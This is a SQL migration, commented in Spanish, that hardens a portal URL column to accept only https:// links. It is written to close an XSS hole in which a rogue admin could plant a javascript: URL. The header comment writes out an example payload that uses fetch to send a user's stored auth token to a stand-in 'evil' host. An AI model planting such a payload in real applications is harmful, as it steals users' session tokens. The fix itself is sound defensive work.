-- P-PUENTE · CHECK constraint sobre ars.portal_url para que solo acepte https://.
--
-- Contexto: `js/services/ars-bridge.js:launchARSPortal` llama `window.open(ars.portal_url, '_blank', ...)`
-- con el valor de la columna `ars.portal_url` tal como vino de la base.  Hoy esa columna la pueden
-- editar super_admin y admin de SOFA (policy `ars_write` sobre `public.ars`).  Si un admin malicioso
-- —o uno cuya cuenta esté comprometida— setea `portal_url = 'javascript:fetch(evil, {method:"POST",
-- body:localStorage.getItem("sb-…-auth-token")})'`, cualquier usuario cliente que haga click en el
-- botón «Portal PSS» desde Captura ejecuta ese JS en el contexto de la app y filtra su JWT.
--
-- El ancho del impacto (un solo insider → XSS vector contra todos los clientes que usen el botón)
-- justifica defensa en profundidad:
--   capa 1 (esta migración): CHECK de DB que rechace cualquier portal_url que no sea https://.
--   capa 2 (fix de cliente en PR separado): validación en `resolvePortalUrl` que falle-closed.
--
-- Se exige además que no contenga espacios en blanco (evita URLs con `\r\n` que sean parseadas
-- de forma distinta por window.open vs la validación cliente, splitting-based bypass).
--
-- Al 2026-12-10 hay 0 filas con portal_url poblado, así que el CHECK no rompe nada operativo.
--
-- YA APLICADO EN PRODUCCIÓN 2026-12-10 — ver PR #305.

alter table public.ars
  add constraint ars_portal_url_https_only
  check (portal_url is null or portal_url ~ '^https://[^[:space:]]+$')
  not valid;

alter table public.ars validate constraint ars_portal_url_https_only;

comment on constraint ars_portal_url_https_only on public.ars is
  'P-PUENTE · Defensa en profundidad para `js/services/ars-bridge.js:launchARSPortal`. Rechaza portal_url que no sea https:// (bloquea javascript:, data:, http://, y URLs con whitespace que podrían hacer splitting bypass entre window.open y la validación cliente). Ver `js/services/ars-bridge.js:resolvePortalUrl` para la capa cliente equivalente.';
